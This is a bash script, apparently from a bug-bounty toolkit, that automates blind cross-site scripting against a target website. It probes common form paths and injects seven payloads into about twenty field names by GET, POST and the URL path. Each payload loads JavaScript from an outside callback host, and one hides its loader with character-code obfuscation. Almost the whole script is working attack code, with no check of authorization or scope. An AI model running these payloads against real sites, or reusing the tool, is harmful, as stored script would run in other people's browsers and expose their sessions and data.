#!/usr/bin/env bash
set -euo pipefail

usage() {
  echo "Usage: $0 <target> <output_dir>"
  echo "  target     - URL or domain to inject blind XSS payloads into"
  echo "  output_dir - Directory for output files"
  echo ""
  echo "Environment variables:"
  echo "  BB_XSS_CALLBACK - Callback URL for blind XSS (e.g., https://your.interactsh.com)"
  echo ""
  echo "Exit codes:"
  echo "  0 - Success"
  echo "  1 - General error"
  echo "  3 - Rate limited"
  echo "  4 - Tool crash"
  echo "  5 - Fatal error"
  exit 1
}

[ $# -lt 2 ] && usage

TARGET="$1"
OUTPUT_DIR="$2"

mkdir -p "$OUTPUT_DIR"

for tool in curl jq; do
  if ! command -v "$tool" &>/dev/null; then
    echo "[ERROR] Required tool not found: $tool" >&2
    exit 5
  fi
done

if [[ "$TARGET" != http* ]]; then
  TARGET="https://$TARGET"
fi

TIMESTAMP=$(date -u +"%Y-%m-%dT%H:%M:%SZ")

# Resolve callback URL
CALLBACK_URL="${BB_XSS_CALLBACK:-}"
if [ -z "$CALLBACK_URL" ]; then
  # Try to use interactsh-client if available
  if command -v interactsh-client &>/dev/null; then
    echo "[*] Starting interactsh-client for callback..." >&2
    CALLBACK_URL="$(interactsh-client -server https://interactsh.com -n 1 2>/dev/null | head -1 || true)"
  fi
fi

if [ -z "$CALLBACK_URL" ]; then
  CALLBACK_URL="https://blind-xss-placeholder.example.com/bb-hunter"
  echo "[WARN] BB_XSS_CALLBACK not set. Using placeholder: $CALLBACK_URL" >&2
  echo "[WARN] Replace with your actual interactsh/XSS Hunter URL before running" >&2
fi

echo "[*] Using callback URL: $CALLBACK_URL" >&2

# XSS Payloads
PAYLOADS=(
  "<script src=\"${CALLBACK_URL}/1.js\"></script>"
  "\"><script src=\"${CALLBACK_URL}/2.js\"></script>"
  "'><script src=\"${CALLBACK_URL}/3.js\"></script>"
  "<img src=x onerror=\"var s=document.createElement('script');s.src='${CALLBACK_URL}/4.js';document.head.appendChild(s)\">"
  "<svg onload=\"var s=document.createElement('script');s.src='${CALLBACK_URL}/5.js';document.head.appendChild(s)\">"
  "javascript:eval(String.fromCharCode(118,97,114,32,115,61,100,111,99,117,109,101,110,116,46,99,114,101,97,116,101,69,108,101,109,101,110,116,40,39,115,99,114,105,112,116,39,41,59,115,46,115,114,99,61,39))+'${CALLBACK_URL}/6.js';"
  "<details open ontoggle=\"var s=document.createElement('script');s.src='${CALLBACK_URL}/7.js';document.body.appendChild(s)\">"
)

# Target input field names
FIELD_NAMES=("name" "email" "message" "comment" "feedback" "search" "q" "url" "title" "description" "content" "subject" "body" "text" "query" "input" "data" "value" "username" "user")

INJECTIONS=()

inject_into_form() {
  local url="$1"
  local field="$2"
  local payload="$3"
  local method="${4:-POST}"

  local payload_encoded
  payload_encoded=$(python3 -c "import urllib.parse; print(urllib.parse.quote('''$payload'''))" 2>/dev/null || \
    echo "$payload" | sed 's/ /%20/g;s/</%3C/g;s/>/%3E/g;s/"/%22/g')

  local response_code
  if [ "$method" = "GET" ]; then
    response_code=$(curl -sk -o /dev/null -w "%{http_code}" -m 15 \
      "${url}?${field}=${payload_encoded}" 2>/dev/null) || true
  else
    response_code=$(curl -sk -o /dev/null -w "%{http_code}" -m 15 \
      -X POST \
      -d "${field}=${payload_encoded}" \
      "$url" 2>/dev/null) || true
  fi

  local field_safe
  field_safe=$(echo "$field" | sed 's/"/\\"/g')
  local payload_safe
  payload_safe=$(echo "$payload" | sed 's/"/\\"/g' | sed 's/\\/\\\\/g')
  local url_safe
  url_safe=$(echo "$url" | sed 's/"/\\"/g')

  echo "{\"url\":\"$url_safe\",\"field\":\"$field_safe\",\"method\":\"$method\",\"payload_index\":$(echo "${PAYLOADS[@]}" | tr ' ' '\n' | grep -n "$payload" | head -1 | cut -d: -f1 || echo 0),\"response_code\":\"$response_code\",\"callback_url\":\"$CALLBACK_URL\",\"injected\":true}"
}

echo "[*] Starting blind XSS injection on $TARGET" >&2

# Discover forms on the target
echo "[*] Discovering pages to inject..." >&2
PAGES=("$TARGET")
PATHS=("/contact" "/feedback" "/search" "/register" "/signup" "/profile" "/comment" "/review" "/support" "/help" "/submit")
for path in "${PATHS[@]}"; do
  url="${TARGET%/}${path}"
  http_code=$(curl -sk -o /dev/null -w "%{http_code}" -m 10 "$url" 2>/dev/null) || true
  if [ -n "$http_code" ] && [ "$http_code" != "404" ] && [ "$http_code" != "000" ]; then
    PAGES+=("$url")
  fi
done

PAYLOAD_IDX=0
for page in "${PAGES[@]}"; do
  echo "[*] Injecting into page: $page" >&2
  payload="${PAYLOADS[$((PAYLOAD_IDX % ${#PAYLOADS[@]}))]}"

  for field in "${FIELD_NAMES[@]}"; do
    # GET injection
    RESULT=$(inject_into_form "$page" "$field" "$payload" "GET")
    INJECTIONS+=("$RESULT")

    # POST injection
    RESULT=$(inject_into_form "$page" "$field" "$payload" "POST")
    INJECTIONS+=("$RESULT")
  done

  # Also inject into URL path segments
  RESULT=$(inject_into_form "${page}/${PAYLOADS[0]}" "path" "${PAYLOADS[0]}" "GET")
  INJECTIONS+=("$RESULT")

  PAYLOAD_IDX=$((PAYLOAD_IDX + 1))
done

INJECTIONS_JSON=$(printf '%s\n' "${INJECTIONS[@]}" | jq -s '.')
TOTAL_INJECTED=$(echo "$INJECTIONS_JSON" | jq '[.[] | select(.injected == true)] | length')

cat > "$OUTPUT_DIR/blind_xss_inject_results.json" <<EOF
{
  "scan_type": "blind_xss_inject",
  "target": "$TARGET",
  "timestamp": "$TIMESTAMP",
  "callback_url": "$CALLBACK_URL",
  "note": "Injection log only. Check callback server for actual XSS triggers.",
  "summary": {
    "pages_tested": ${#PAGES[@]},
    "total_injections": $TOTAL_INJECTED,
    "payloads_used": ${#PAYLOADS[@]},
    "fields_targeted": ${#FIELD_NAMES[@]}
  },
  "injections": $INJECTIONS_JSON
}
EOF

echo "[*] Blind XSS injection complete. Log: $OUTPUT_DIR/blind_xss_inject_results.json" >&2
echo "[*] Total injections: $TOTAL_INJECTED" >&2
echo "[*] Monitor $CALLBACK_URL for callbacks indicating successful XSS" >&2

exit 0
